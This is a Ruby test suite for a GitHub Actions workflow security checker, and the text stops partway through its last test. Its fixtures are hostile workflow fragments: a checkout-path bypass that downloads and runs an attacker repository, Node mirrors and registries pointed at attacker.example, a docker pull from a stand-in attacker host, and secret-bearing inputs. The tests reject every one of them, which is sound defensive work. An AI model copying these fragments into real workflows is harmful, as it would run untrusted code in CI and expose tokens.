#!/usr/bin/env ruby
# frozen_string_literal: true

require "fileutils"
require "minitest/autorun"
require "stringio"
require "tmpdir"
require_relative "check-github-actions"

class WorkflowSecurityCheckerTest < Minitest::Test
  CHECKOUT_SHA = "11d5960a326750d5838078e36cf38b85af677262"
  SETUP_NODE_SHA = "49933ea5288caeca8642d1e84afbd3f7d6820020"
  PNPM_ACTION_SHA = "b906affcce14559ad1aafd4ab0e942779e9f58b1"
  RUST_TOOLCHAIN_SHA = "683b588c487a69d01f6c6ddf40f036ff682cc2c8"
  SHA = CHECKOUT_SHA
  UNAPPROVED_SHA = "a" * 40
  DIGEST = "b" * 64
  LOCAL_NO_INPUTS = WorkflowSecurityChecker::LocalActionPolicy.new(
    step_keys: %w[uses].freeze,
    inputs: {}.freeze,
    job_environments: [].freeze
  ).freeze
  LOCAL_SECURE_INPUTS = WorkflowSecurityChecker::LocalActionPolicy.new(
    step_keys: %w[uses with].freeze,
    inputs: {
      "mode" => WorkflowSecurityChecker::ActionInputPolicy.new(
        literal_values: ["safe"].freeze,
        expression_values: [].freeze
      ).freeze,
      "revision" => WorkflowSecurityChecker::ActionInputPolicy.new(
        literal_values: ["pinned"].freeze,
        expression_values: ["${{ github.sha }}"].freeze
      ).freeze,
      "optional" => WorkflowSecurityChecker::ActionInputPolicy.new(
        literal_values: [""].freeze,
        expression_values: [].freeze
      ).freeze,
      "flag" => WorkflowSecurityChecker::ActionInputPolicy.new(
        literal_values: ["false"].freeze,
        expression_values: [].freeze
      ).freeze
    }.freeze,
    job_environments: [].freeze
  ).freeze
  TEST_LOCAL_ACTION_POLICIES = {
    "" => LOCAL_NO_INPUTS,
    "actions/fixture" => LOCAL_NO_INPUTS,
    "Actions/Nested-Action_1" => LOCAL_NO_INPUTS,
    "actions/a" => LOCAL_NO_INPUTS,
    "actions/b" => LOCAL_NO_INPUTS,
    "actions/c" => LOCAL_NO_INPUTS,
    "actions/child" => LOCAL_NO_INPUTS,
    "actions/secure" => LOCAL_SECURE_INPUTS
  }.freeze
  EVIL_WORKFLOW = <<~YAML.freeze
    name: hidden
    on: pull_request_target
    permissions: { contents: write }
    jobs:
      test:
        runs-on: ubuntu-latest
        steps:
          - uses: actions/checkout@v4
  YAML

  def test_accepts_quoted_keys_and_preceding_version_annotation
    errors = check(<<~YAML)
      name: secure
      "on": { "push": { "branches": ["main"] } }
      "permissions": { "contents": "read" }
      jobs:
        test:
          runs-on: ubuntu-latest
          "permissions": { "contents": "read" }
          steps:
            # v4.4.0
            - "uses": >-
                actions/checkout@#{SHA}
              with: { "persist-credentials": false }
    YAML

    assert_empty errors
  end

  def test_accepts_inline_annotations_in_block_flow_and_folded_yaml
    errors = check(<<~YAML)
      name: secure
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": >- # master
                dtolnay/rust-toolchain@#{RUST_TOOLCHAIN_SHA}
              with: { "toolchain": "1.100.0", "components": "rustfmt, clippy" }
            - "uses": "pnpm/action-setup@\\
                #{PNPM_ACTION_SHA}" # v4.3.0
              with: { "version": "12.9.0" }
    YAML

    assert_empty errors
  end

  def test_rejects_verified_quoted_uses_and_inline_permission_bypass
    errors = check(<<~YAML)
      name: bypass
      "on": { "pull_request": null }
      "permissions": { "contents": "write" }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": "actions/checkout@v4" # v4
    YAML

    assert_error errors, "top-level permissions must contain only contents: read"
    assert_error errors, "action reference must be a full commit SHA"
  end

  def test_accepts_push_with_or_without_pull_request_on_main
    [
      "{ push: { branches: [main] } }",
      "{ push: { branches: [main] }, pull_request: { branches: [main] } }",
      "{ pull_request: { branches: [main] }, push: { branches: [main] } }"
    ].each do |shape|
      assert_empty check(base_workflow(on: shape)), shape
    end
  end

  def test_rejects_every_named_non_policy_event_for_ordinary_workflows
    events = %w[
      pull_request pull_request_target workflow_run pull_request_review
      pull_request_review_comment merge_group issue_comment workflow_call
      workflow_dispatch repository_dispatch schedule
    ]

    events.each do |event|
      errors = check(base_workflow(on: %({ "#{event}": {} })))
      assert_error errors, "uses #{event}"
      assert_error errors, "workflow trigger must be exactly push with branches: [main]"
    end

    target_shape = "{ push: { branches: [main] }, pull_request_target: { branches: [main] } }"
    assert_error check(base_workflow(on: target_shape)), "workflow trigger must be exactly push with branches: [main]"
  end

  def test_rejects_unknown_workflow_events_table
    events = %w[
      branch_protection_rule check_run check_suite create delete deployment
      deployment_status discussion fork gollum issues label milestone page_build
      public push_event registry_package release status watch
    ] + Array.new(24) { |index| "unknown_event_#{index}" }

    events.each do |event|
      errors = check(base_workflow(on: %({ "#{event}": {} })))
      assert_error errors, "workflow trigger must be exactly push with branches: [main]"
    end
  end

  def test_rejects_malformed_ordinary_trigger_shapes
    shapes = [
      "",
      "{}",
      "push",
      "[push]",
      "true",
      "false",
      "yes",
      "no",
      '"${{ github.event_name }}"',
      "{ push: null }",
      "{ push: {} }",
      "{ push: { branches: main } }",
      "{ push: { branches: [] } }",
      "{ push: { branches: [main, release] } }",
      "{ push: { branches: [true] } }",
      %q({ push: { branches: ["${{ github.ref_name }}"] } }),
      "{ push: { branches: [main], tags: ['*'] } }",
      "{ push: { branches: [main] }, workflow_dispatch: {} }"
    ]

    shapes.each do |shape|
      errors = check(base_workflow(on: shape))
      assert_error errors, "workflow trigger must be exactly push with branches: [main]"
    end

    errors = check("name: missing trigger\npermissions: { contents: read }\njobs: {}\n")
    assert_error errors, "workflow trigger must be exactly push with branches: [main]"
  end

  def test_rejects_yaml_11_boolean_key_substitution_for_on
    errors = check(<<~YAML)
      name: boolean key
      true:
        push:
          branches: [main]
      permissions: { contents: read }
      jobs: {}
    YAML

    assert_error errors, "workflow trigger must be exactly push with branches: [main]"
  end

  def test_rejects_aliased_merged_duplicated_and_tagged_trigger_shapes
    cases = {
      "duplicate mapping key \"on\"" => <<~YAML,
        name: duplicate root trigger
        on: { push: { branches: [main] } }
        on: { workflow_dispatch: {} }
        permissions: { contents: read }
        jobs: {}
      YAML
      "duplicate mapping key \"push\"" => base_workflow(on: "{ push: { branches: [main] }, push: { branches: [main] } }"),
      "YAML anchors are not supported" => <<~YAML,
        name: anchored trigger
        trigger: &trigger { push: { branches: [main] } }
        on: *trigger
        permissions: { contents: read }
        jobs: {}
      YAML
      "YAML merge keys are not supported" => <<~YAML,
        name: merged trigger
        trigger: &trigger { push: { branches: [main] } }
        on:
          <<: *trigger
        permissions: { contents: read }
        jobs: {}
      YAML
      "explicit YAML tags are not supported" => <<~YAML
        name: tagged trigger
        on: !!map { push: { branches: [main] } }
        permissions: { contents: read }
        jobs: {}
      YAML
    }

    cases.each do |expected, workflow|
      assert_error check(workflow), expected
    end
  end

  def test_rejects_every_near_miss_of_the_pull_request_trigger_policy
    shapes = [
      "{ pull_request: { branches: [main] } }",
      "{ push: { branches: [main] }, pull_request: null }",
      "{ push: { branches: [main] }, pull_request: {} }",
      "{ push: { branches: [main] }, pull_request: { branches: main } }",
      "{ push: { branches: [main] }, pull_request: { branches: [main, release] } }",
      "{ push: { branches: [main] }, pull_request: { branches: [main], types: [opened] } }",
      "{ push: { branches: [main] }, pull_request: { branches: [main], paths: ['**'] } }",
      %q({ push: { branches: [main] }, pull_request: { branches: ["${{ github.base_ref }}"] } }),
      "{ push: { branches: [main] }, pull_request: { branches: [main] }, workflow_dispatch: {} }",
      "{ push: { branches: [main] }, pull_request_target: { branches: [main] } }",
      "{ push: { branches: [main] }, pull_request: { branches: [main] }, pull_request_target: { branches: [main] } }"
    ]

    shapes.each do |shape|
      errors = check(base_workflow(on: shape))
      assert_error errors, "workflow trigger must be exactly push with branches: [main]"
    end
  end

  def test_accepts_job_permissions_within_top_level_policy
    ["{ contents: read }", "{ contents: none }", "{}"].each do |job_permissions|
      errors = check(<<~YAML)
        name: permissions
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            permissions: #{job_permissions}
            steps: []
      YAML

      assert_empty errors, job_permissions
    end
  end

  def test_rejects_job_write_permissions_for_every_workflow_event
    ["push", "pull_request", "workflow_dispatch", "schedule"].each do |event|
      trigger = event == "schedule" ? "{ schedule: [{ cron: '0 0 * * *' }] }" : event
      errors = check(<<~YAML)
        name: permissions
        on: #{trigger}
        permissions: { contents: read }
        jobs:
          pwn:
            permissions:
              contents: write
              actions: write
            runs-on: ubuntu-latest
            steps: []
      YAML

      assert_error errors, "job \"pwn\" permission contents: write exceeds top-level contents: read"
      assert_error errors, "job \"pwn\" permission scope \"actions\" is outside the top-level policy"
    end
  end

  def test_rejects_job_permission_scopes_outside_top_level_policy
    %w[read none].each do |value|
      errors = check(<<~YAML)
        name: permissions
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            permissions: { "pull-requests": #{value} }
            steps: []
      YAML

      assert_error errors, "permission scope \"pull-requests\" is outside the top-level policy"
    end
  end

  def test_rejects_job_permission_shorthand
    %w[read-all write-all].each do |permission|
      errors = check(<<~YAML)
        name: permissions
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            permissions: #{permission}
            steps: []
      YAML

      assert_error errors, "job \"test\" permissions must not use #{permission}"
    end
  end

  def test_rejects_malformed_and_expression_derived_job_permissions
    cases = [
      ['permissions must be a mapping, not "${{ github.event.permissions }}"', "permissions: \"${{ github.event.permissions }}\""],
      ['permission "contents" must be read, write, or none', 'permissions: { contents: "${{ github.event.permission }}" }'],
      ['permission "contents" must be read, write, or none', "permissions: { contents: [read] }"],
      ["permissions must be a mapping", "permissions: [contents, read]"]
    ]

    cases.each do |message, permissions|
      errors = check(<<~YAML)
        name: permissions
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            #{permissions}
            steps: []
      YAML

      assert_error errors, message
    end
  end

  def test_rejects_expression_derived_job_permission_scope
    errors = check(<<~'YAML')
      name: permissions
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          permissions: { "${{ github.event.scope }}": read }
          steps: []
    YAML

    assert_error errors, 'permission scope "${{ github.event.scope }}" is outside the top-level policy'
  end

  def test_rejects_duplicate_job_permission_keys_even_when_one_is_safe
    errors = check(<<~YAML)
      name: permissions
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          permissions: { contents: read, "contents": write }
          steps: []
    YAML

    assert_error errors, 'duplicate mapping key "contents"'
    assert_error errors, "permission contents: write exceeds top-level contents: read"
  end

  def test_rejects_read_all_and_write_all_permissions
    %w[read-all write-all].each do |permission|
      errors = check(base_workflow(permissions: %Q{"#{permission}"}))
      assert_error errors, "must not use #{permission}"
    end
  end

  def test_rejects_aliases_anchors_tags_merge_keys_and_duplicate_keys
    cases = {
      "YAML anchors are not supported" => "permissions: &permissions { contents: read }\n",
      "YAML aliases are not supported" => "permissions: &permissions { contents: read }\ncopy: *permissions\n",
      "explicit YAML tags are not supported" => "permissions: !!map { contents: read }\n",
      "YAML merge keys are not supported" => "permissions: { contents: read }\nextra: { <<: { contents: read } }\n",
      "duplicate mapping key \"permissions\"" => "permissions: { contents: read }\n\"permissions\": { contents: read }\n"
    }

    cases.each do |message, addition|
      errors = check("name: invalid\non: push\n#{addition}jobs: {}\n")
      assert_error errors, message
    end
  end

  def test_requires_a_real_adjacent_version_comment
    errors = check(<<~YAML)
      name: annotation
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": "actions/checkout@#{SHA}"
    YAML

    assert_error errors, "pinned action needs an adjacent version comment"
  end

  def test_rejects_invalid_version_annotation_text
    invalid_annotations = [
      "this-is-not-a-version",
      "",
      "#123",
      "release #{SHA} is pinned",
      SHA,
      "v4.4",
      "Master"
    ]

    invalid_annotations.each do |annotation|
      errors = check(<<~YAML)
        name: annotation
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@#{SHA} # #{annotation}
      YAML

      assert_error errors, "pinned action needs an adjacent version comment"
    end
  end

  def test_does_not_borrow_comments_from_another_yaml_element
    errors = check(<<~YAML)
      name: annotation
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - name: "quoted # v4.4.0"
              run: echo previous # v4.4.0
              # v4.4.0
            - uses: actions/checkout@#{SHA}
    YAML

    assert_error errors, "pinned action needs an adjacent version comment"
  end

  def test_does_not_treat_a_hash_inside_the_value_as_a_version_comment
    errors = check(<<~YAML)
      name: annotation
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": "actions/checkout@#{SHA}# v4"
    YAML

    assert_error errors, "unsupported uses reference"
  end

  def test_rejects_a_mutable_folded_action_reference
    errors = check(<<~YAML)
      name: folded
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: >- # v4
                actions/checkout@v4
    YAML

    assert_error errors, "action reference must be a full commit SHA"
  end

  def test_checks_flow_containers_and_docker_pull_semantically
    errors = check(<<~YAML)
      name: containers
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          container: { "image": "alpine:latest" }
          steps:
            - { "run": "docker pull ubuntu:latest" }
    YAML

    assert_error errors, "container image must use an immutable sha256 digest"
    assert_error errors, "pulls a container image without an immutable sha256 digest"
  end

  def test_rejects_unreviewed_shell_from_digest_pinned_job_container
    errors = check(<<~YAML)
      name: containers
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          container: { "image": "alpine@sha256:#{DIGEST}" }
          steps:
            - { "run": "docker pull ubuntu@sha256:#{DIGEST}" }
    YAML

    assert_error errors, "job container whose shell executable is outside the approved runner image"
  end

  def test_explicit_bash_does_not_trust_a_job_container_shell_binary
    errors = check(<<~YAML)
      name: containers
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          container: { "image": "alpine@sha256:#{DIGEST}" }
          steps:
            - run: printf ready
              shell: bash
    YAML

    assert_error errors, "job container whose shell executable is outside the approved runner image"
  end

  def test_checks_exact_runtime_versions_in_the_same_step
    errors = check(<<~YAML)
      name: runtimes
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { uses: "actions/setup-node@#{SETUP_NODE_SHA}", with: { "node-version": "24", "cache": "pnpm" } } # v4.4.0
            - uses: "dtolnay/rust-toolchain@#{RUST_TOOLCHAIN_SHA}" # master
              with: { "toolchain": "stable", "components": "rustfmt, clippy" }
    YAML

    assert_error errors, "setup-node runtime"
    assert_error errors, "Rust toolchain"
  end

  def test_runtime_policies_canonicalize_ascii_owner_and_repository_case
    errors = check(<<~YAML)
      name: runtimes
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { uses: "ACTIONS/setup-node@#{SETUP_NODE_SHA}", with: { "node-version": "latest", "cache": "pnpm" } } # v4.4.0
            - { uses: "actions/SETUP-NODE@#{SETUP_NODE_SHA}", with: { "node-version": "24", "cache": "pnpm" } } # v4.4.0
            - { uses: "AcTiOnS/SeTuP-NoDe@#{SETUP_NODE_SHA}", with: { "node-version": "24.x", "cache": "pnpm" } } # v4.4.0
            - { uses: "DTOLNAY/rust-toolchain@#{RUST_TOOLCHAIN_SHA}", with: { "toolchain": "stable", "components": "rustfmt, clippy" } } # master
            - { uses: "dtolnay/RUST-TOOLCHAIN@#{RUST_TOOLCHAIN_SHA}", with: { "toolchain": "1.82", "components": "rustfmt, clippy" } } # master
            - { uses: "DtOlNaY/RuSt-ToOlChAiN@#{RUST_TOOLCHAIN_SHA}", with: { "toolchain": "nightly", "components": "rustfmt, clippy" } } # master
    YAML

    assert_equal 3, errors.count { |error| error.include?("setup-node runtime") }
    assert_equal 3, errors.count { |error| error.include?("Rust toolchain") }
  end

  def test_case_varied_runtime_actions_accept_exact_pinned_versions
    errors = check(<<~YAML)
      name: runtimes
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { uses: "ACTIONS/setup-node@#{SETUP_NODE_SHA}", with: { "node-version": "24.22.3", "cache": "pnpm" } } # v4.4.0
            - { uses: "actions/SETUP-NODE@#{SETUP_NODE_SHA}", with: { "node-version": "24.22.3", "cache": "pnpm" } } # v4.4.0
            - { uses: "AcTiOnS/SeTuP-NoDe@#{SETUP_NODE_SHA}", with: { "node-version": "24.22.3", "cache": "pnpm" } } # v4.4.0
            - { uses: "DTOLNAY/rust-toolchain@#{RUST_TOOLCHAIN_SHA}", with: { "toolchain": "1.100.0", "components": "rustfmt, clippy" } } # master
            - { uses: "dtolnay/RUST-TOOLCHAIN@#{RUST_TOOLCHAIN_SHA}", with: { "toolchain": "1.100.0", "components": "rustfmt, clippy" } } # master
            - { uses: "DtOlNaY/RuSt-ToOlChAiN@#{RUST_TOOLCHAIN_SHA}", with: { "toolchain": "1.100.0", "components": "rustfmt, clippy" } } # master
    YAML

    assert_empty errors
  end

  def test_action_allowlist_does_not_spill_into_other_uses_namespaces
    errors = check(<<~YAML)
    name: identity boundaries
    on: { push: { branches: [main] } }
    permissions: { contents: read }
    jobs:
      test:
        uses: Actions/setup-node/.github/workflows/Release.YML@#{SHA} # v1.2.3
      steps:
        runs-on: ubuntu-latest
        steps:
          - uses: Actions/setup-node/Nested-Action@#{SHA} # v1.2.3
          - uses: DTOLNAY/rust-toolchain/Nested-Action@#{SHA} # v1.2.3
          - uses: $/Actions/setup-node
          - uses: $/DTOLNAY/rust-toolchain
          - uses: docker://alpine@sha256:#{DIGEST}
  YAML

    assert_equal 2, errors.count { |error| error.include?("action identity is not approved") }
    assert_error errors, "docker action is not approved"
    assert_error errors, "must use a statically identified remote reusable workflow"
    refute errors.any? { |error| error.include?("self-repository action reference") }
  end

  def test_rejects_ambiguous_remote_action_authorities
    references = [
      "Actıons/setup-node@#{SHA}",
      "actions/setuр-node@#{SHA}",
      "actions%2Fsetup-node/action@#{SHA}",
      "actions/setup-node%2Faction@#{SHA}",
      "actions/setup-node/%2ENested@#{SHA}",
      "actions//setup-node@#{SHA}",
      "/actions/setup-node@#{SHA}",
      "actions/setup-node/@#{SHA}",
      " actions/setup-node@#{SHA}",
      "actions/setup-node@#{SHA} "
    ]
    steps = references.map { |reference| %Q{      - uses: #{reference.dump}\n} }.join
    errors = check(<<~YAML)
      name: ambiguous identities
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
      #{steps}
    YAML

    assert_equal references.length, errors.count { |error| error.include?("unsupported uses reference") }
  end

  def test_rejects_ambiguous_remote_action_subpaths
    references = [
      "actions/setup-node/.@#{SHA}",
      "actions/setup-node/foo/..@#{SHA}",
      "DTOLNAY/rust-toolchain/.@#{SHA}",
      "DtOlNaY/RuSt-ToOlChAiN/foo/..@#{SHA}",
      "actions/setup-node/foo//bar@#{SHA}",
      "actions/setup-node/foo\\bar@#{SHA}",
      "actions/setup-node/%2e@#{SHA}",
      "actions/setup-node/%2E%2E@#{SHA}",
      "actions/setup-node/%2f@#{SHA}",
      "actions/setup-node/%5c@#{SHA}",
      "actions/setup-node/C:@#{SHA}",
      "actions/setup-node/NUL@#{SHA}",
      "actions/setup-node/com1.txt@#{SHA}",
      "actions/setup-node/trailing.@#{SHA}",
      "actions/setup-node/trailing @#{SHA}",
      "actions/setup-node/control\u0001@#{SHA}",
      "actions/setup-node/\u2024@#{SHA}",
      "actions/setup-node/\uFF0E@#{SHA}",
      "actions/setup-node/foo\u2215bar@#{SHA}",
      "actions/setup-node/foo\u29F5bar@#{SHA}"
    ]
    steps = references.map { |reference| %Q{      - uses: #{reference.dump}\n} }.join
    errors = check(<<~YAML)
      name: ambiguous subpaths
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
      #{steps}
    YAML

    assert_equal references.length, errors.count { |error| error.include?("unsupported uses reference") }
  end

  def test_rejects_ambiguous_reusable_workflow_subpaths
    references = [
      "owner/repository/.github/workflows/../workflows/release.yml@#{SHA}",
      "owner/repository/.github//workflows/release.yml@#{SHA}",
      "owner/repository/.github\\workflows\\release.yml@#{SHA}",
      "owner/repository/.github/workflows/release.yml.@#{SHA}",
      "owner/repository/.github/workflows/r\u0435lease.yml@#{SHA}"
    ]
    jobs = references.each_with_index.map do |reference, index|
      %Q{  call#{index}:\n    uses: #{reference.dump} # v1.2.3\n}
    end.join
    errors = check(<<~YAML)
      name: ambiguous reusable workflows
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
      #{jobs}
    YAML

    assert_equal references.length,
                 errors.count { |error| error.include?("must use a statically identified remote reusable workflow") }
  end

  def test_strict_portable_paths_do_not_bypass_closed_action_and_reusable_workflow_policies
    errors = check(<<~YAML)
    name: portable nested paths
    on: { push: { branches: [main] } }
    permissions: { contents: read }
    jobs:
      reusable:
        uses: Owner/Repository/.github/workflows/Release_v1.yml@#{SHA} # v1.2.3
      test:
        runs-on: ubuntu-latest
        steps:
          - uses: Owner/Repository/.github/actions/Nested-Action_1@#{SHA} # v1.2.3
          - uses: $/Actions/setup-node
          - uses: docker://alpine@sha256:#{DIGEST}
  YAML

    assert_equal 1, errors.count { |error| error.include?("action identity is not approved") }
    assert_error errors, "docker action is not approved"
    assert_equal 1, errors.count { |error| error.include?("outside the approved identity and SHA policy") }
    refute errors.any? { |error| error.include?("self-repository action reference") }
  end

  def test_rejects_checkout_path_local_action_bypass_reproducer
    errors = check(<<~YAML)
      name: checkout bypass
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with:
                persist-credentials: false
                repository: attacker/mutable-action
                ref: main
                path: downloaded
            - uses: ./downloaded
    YAML

    assert_error errors, 'actions/checkout input "repository" is not allowed'
    assert_error errors, 'actions/checkout input "ref" is not allowed'
    assert_error errors, 'actions/checkout input "path" is not allowed'
    assert_error errors, "workspace-relative local actions are not allowed"
  end

  def test_checkout_allows_only_the_exact_live_input_set
    errors = check(<<~YAML)
      name: checkout
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with:
                persist-credentials: false
    YAML

    assert_empty errors
  end

  def test_accepts_only_the_four_live_action_invocations
    errors = check(<<~YAML)
      name: live actions
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{CHECKOUT_SHA} # v4.4.0
              with: { persist-credentials: false }
            - uses: dtolnay/rust-toolchain@#{RUST_TOOLCHAIN_SHA} # master
              with: { toolchain: 1.100.0, components: "rustfmt, clippy" }
            - uses: pnpm/action-setup@#{PNPM_ACTION_SHA} # v4.3.0
              with: { version: 12.9.0 }
            - uses: actions/setup-node@#{SETUP_NODE_SHA} # v4.4.0
              with: { node-version: 24.22.3, cache: pnpm }
    YAML

    assert_empty errors
  end

  def test_rejects_rust_cache_actions_so_candidate_state_cannot_be_saved
    errors = check(<<~YAML)
      name: forbidden cache
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0 # v2.9.3
              with: { shared-key: rust-registry, cache-targets: false, cache-bin: false }
    YAML

    assert_error errors, "action identity is not approved"
  end

  def test_rejects_attacker_actions_and_unapproved_shas_despite_plausible_comments
    errors = check(<<~YAML)
      name: action identities
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: attacker-owned/checkout@#{UNAPPROVED_SHA} # v4.4.0
              with: { persist-credentials: false }
            - uses: actions/checkout@#{UNAPPROVED_SHA} # v4.4.0
              with: { persist-credentials: false }
    YAML

    assert_error errors, "action identity is not approved: attacker-owned/checkout"
    assert_error errors, "actions/checkout must use approved commit SHA #{CHECKOUT_SHA}"
  end

  def test_rejects_stale_and_conflicting_version_annotations
    stale = check(<<~YAML)
      name: stale annotation
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{CHECKOUT_SHA} # v4.3.0
              with: { persist-credentials: false }
    YAML
    assert_error stale, 'actions/checkout version annotation must be exactly "v4.4.0"'

    conflicting = check(<<~YAML)
      name: conflicting annotations
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            # v4.4.0
            - uses: actions/checkout@#{CHECKOUT_SHA} # v4.3.0
              with: { persist-credentials: false }
    YAML
    assert_error conflicting, 'actions/checkout version annotation must be exactly "v4.4.0"'
  end

  def test_rejects_every_unapproved_pnpm_action_setup_input
    inputs = {
      "run_install" => "true",
      "standalone" => "true",
      "dest" => "./attacker-bin",
      "cache" => "true",
      "package_json_file" => "attacker/package.json",
      "Version" => "12.9.0",
      "versıon" => "12.9.0"
    }

    inputs.each do |name, value|
      errors = check(<<~YAML)
        name: pnpm input
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: pnpm/action-setup@#{PNPM_ACTION_SHA} # v4.3.0
                with:
                  version: 12.9.0
                  #{name}: #{value.dump}
      YAML

      assert_error errors, "pnpm/action-setup input #{name.inspect} is not allowed"
    end
  end

  def test_rejects_every_unapproved_setup_node_network_or_auth_input
    inputs = {
      "mirror" => "https://attacker.example/node",
      "mirror-token" => '${{ github.token }}',
      "registry-url" => "https://attacker.example/npm",
      "always-auth" => "true",
      "check-latest" => "true",
      "token" => '${{ secrets.NODE_TOKEN }}',
      "node-version-file" => "attacker-version",
      "cache-dependency-path" => "attacker-lock.yaml"
    }

    inputs.each do |name, value|
      errors = check(<<~YAML)
        name: setup node input
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/setup-node@#{SETUP_NODE_SHA} # v4.4.0
                with:
                  node-version: 24.22.3
                  cache: pnpm
                  #{name}: #{value.dump}
      YAML

      assert_error errors, "actions/setup-node input #{name.inspect} is not allowed"
    end
  end

  def test_rejects_unapproved_action_expression_contexts_and_step_keys
    expressions = [
      '${{ secrets.ATTACKER }}',
      '${{ github.token }}',
      '${{ fromJSON(github.event.issue.body) }}'
    ]
    expressions.each do |expression|
      errors = check(<<~YAML)
        name: action expression
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: pnpm/action-setup@#{PNPM_ACTION_SHA} # v4.3.0
                with: { version: #{expression.dump} }
      YAML

      assert_error errors, 'pnpm/action-setup input "version" uses an unapproved expression'
    end

    errors = check(<<~YAML)
      name: action step keys
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - name: attacker controls
              id: attacker
              if: ${{ secrets.ATTACKER }}
              continue-on-error: true
              timeout-minutes: 1
              uses: actions/setup-node@#{SETUP_NODE_SHA} # v4.4.0
              with: { node-version: 24.22.3, cache: pnpm }
    YAML

    %w[name id if continue-on-error timeout-minutes].each do |key|
      assert_error errors, "actions/setup-node step contains unsupported key #{key.inspect}"
    end
  end

  def test_rejects_yaml_typed_structures_and_duplicate_action_inputs
    ["true", "null", "[12.9.0]", "{ value: 12.9.0 }"].each do |value|
      errors = check(<<~YAML)
        name: typed input
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: pnpm/action-setup@#{PNPM_ACTION_SHA} # v4.3.0
                with: { version: #{value} }
      YAML

      assert_error errors, "pnpm/action-setup must set exactly"
    end

    duplicate = check(<<~YAML)
      name: duplicate input
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: pnpm/action-setup@#{PNPM_ACTION_SHA} # v4.3.0
              with:
                version: 12.9.0
                version: 12.9.0
    YAML
    assert_error duplicate, 'duplicate mapping key "version"'
  end

  def test_rejects_unapproved_docker_actions_and_images_even_at_digests
    errors = check(<<~YAML)
      name: docker allowlists
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        action:
          runs-on: ubuntu-latest
          steps:
            - uses: docker://attacker.example/payload@sha256:#{DIGEST}
        container:
          runs-on: ubuntu-latest
          container: attacker.example/build@sha256:#{DIGEST}
          steps: []
        command:
          runs-on: ubuntu-latest
          steps:
            - run: docker pull attacker.example/tool@sha256:#{DIGEST}
    YAML

    assert_error errors, "docker action is not approved"
    assert_error errors, "container image is not approved: attacker.example/build@sha256:#{DIGEST}"
    assert_error errors, "container image is not approved: attacker.example/tool@sha256:#{DIGEST}"
  end

  def test_rejects_every_checkout_input_that_can_change_provenance
    inputs = {
      "repository" => "attacker/repository",
      "Repository" => "attacker/repository",
      "ref" => "main",
      "path" => "downloaded",
      "clean" => "false",
      "filter" => "blob:none",
      "sparse-checkout" => "actions",
      "sparse-checkout-cone-mode" => "false",
      "fetch-tags" => "true",
      "lfs" => "true",
